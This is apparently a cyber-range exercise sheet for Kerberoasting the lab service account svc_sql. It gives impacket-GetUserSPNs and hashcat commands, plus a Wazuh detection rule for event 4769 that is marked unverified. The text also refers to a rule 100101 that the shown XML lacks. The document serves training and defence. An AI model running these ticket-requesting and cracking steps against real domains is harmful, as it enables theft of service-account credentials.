# 2. Kerberoasting `svc_sql`

| | |
|---|---|
| ATT&CK | T1558.003 Steal or Forge Kerberos Tickets: Kerberoasting |
| From | kali 10.10.10.50 |
| Target | dc01 10.10.10.10, account `svc_sql` (SPN `MSSQLSvc/sql01.lab.local:1433`) |
| You need | One domain user's password: `jdoe`, value `AD_USER_PASSWORD` in `.env` on your workstation |

## Objective

Starting as an ordinary domain user, request a service ticket for `svc_sql`, take it offline and crack it. Then make Wazuh alert on the request, which it most likely does not do out of the box.

Any authenticated user can ask the DC for a ticket to any SPN. Part of that ticket is encrypted with the service account's password, so a weak service password falls to an offline guess with no further contact with the DC.

## Steps

On `kali`:

```bash
mkdir -p ~/ex02 && cd ~/ex02

# 1. Find accounts with an SPN (prompts for jdoe's password)
impacket-GetUserSPNs lab.local/jdoe -dc-ip 10.10.10.10

# 2. Request a service ticket for svc_sql and save the crackable part
impacket-GetUserSPNs lab.local/jdoe -dc-ip 10.10.10.10 -request-user svc_sql -outputfile svc_sql.kerberoast

# 3. Which encryption did the DC use?
cut -c1-16 svc_sql.kerberoast     # $krb5tgs$23$ = RC4, $krb5tgs$18$ = AES256
```

Step 4 cracks the hash. The lab's practice passwords are random, so a public wordlist will not find them. To play the part of a weak password, put the real one in a small list with a few decoys:

```bash
# 4. Paste AD_USER_PASSWORD from .env where shown
printf '%s\n' 'Summer2026!' 'Password1' 'Sql2026!' 'PASTE_AD_USER_PASSWORD' > words.txt

hashcat -m 13100 svc_sql.kerberoast words.txt   # RC4 ($krb5tgs$23$)
hashcat -m 19700 svc_sql.kerberoast words.txt   # AES256 ($krb5tgs$18$)
hashcat -m 13100 svc_sql.kerberoast --show
```

If hashcat reports no device inside the VM, install a CPU OpenCL runtime (`sudo apt install pocl-opencl-icd`) and try again.

## What Wazuh should show (UNVERIFIED)

The DC logs event **4769** (a Kerberos service ticket was requested) for step 2, with `serviceName` `svc_sql`, client address `::ffff:10.10.10.50` and `ticketEncryptionType` `0x17` (RC4) or `0x12` (AES256). Domain controllers audit this by default; if it is missing, check `auditpol /get /subcategory:"Kerberos Service Ticket Operations"` on dc01.

Every logon in the domain produces 4769 events, so the stock ruleset most likely keeps them below the alert threshold and the dashboard shows nothing. That is the expected starting point.

The build installs this rule on the `wazuh` VM as `/var/ossec/etc/rules/cyberrange_rules.xml` (source: `ansible/roles/wazuh_manager/files/cyberrange_rules.xml`). It is not yet confirmed on a real build, so check whether it fires and tune it if not:

```xml
<group name="local,windows,kerberoasting,">
  <!-- Service ticket for a user account (not a computer account or krbtgt) over RC4. UNVERIFIED. -->
  <rule id="100100" level="10">
    <if_group>windows</if_group>
    <field name="win.system.eventID">^4769$</field>
    <field name="win.eventdata.ticketEncryptionType">^0x17$</field>
    <field name="win.eventdata.serviceName" type="pcre2" negate="yes">(\$$|^krbtgt$)</field>
    <description>Possible Kerberoasting: RC4 service ticket for $(win.eventdata.serviceName) requested by $(win.eventdata.targetUserName)</description>
    <mitre>
      <id>T1558.003</id>
    </mitre>
  </rule>
</group>
```

To find the raw event first: Threat Hunting, filter `data.win.system.eventID: 4769`. If the dashboard has no 4769 events at all, the agent forwards them but no rule stores them; the local rule above is what makes them visible.

Recent Windows updates move domain controllers away from RC4 for accounts without an explicit encryption setting. If your ticket came back as AES256 (`0x12`), rule 100100 stays silent and rule 100101 fires instead, at level 5: AES tickets are normal traffic, so the signal is weaker, but on a small domain a service ticket for a user account is still worth seeing. Write down which encryption you got.

## Write it up

- Encryption type of the ticket and the hashcat mode that cracked it.
- Did the stock ruleset alert? Did your local rule alert, at what level, on which agent?
- Mitigation for the findings table: a long random password or a group managed service account (gMSA) for `svc_sql`, and AES only for service accounts.

## Cleanup

```bash
rm -rf ~/ex02
rm -f ~/.local/share/hashcat/hashcat.potfile ~/.hashcat/hashcat.potfile
```

The potfile holds the cracked password. Keep the local rule if you want it for later scenarios, otherwise restore your snapshot.
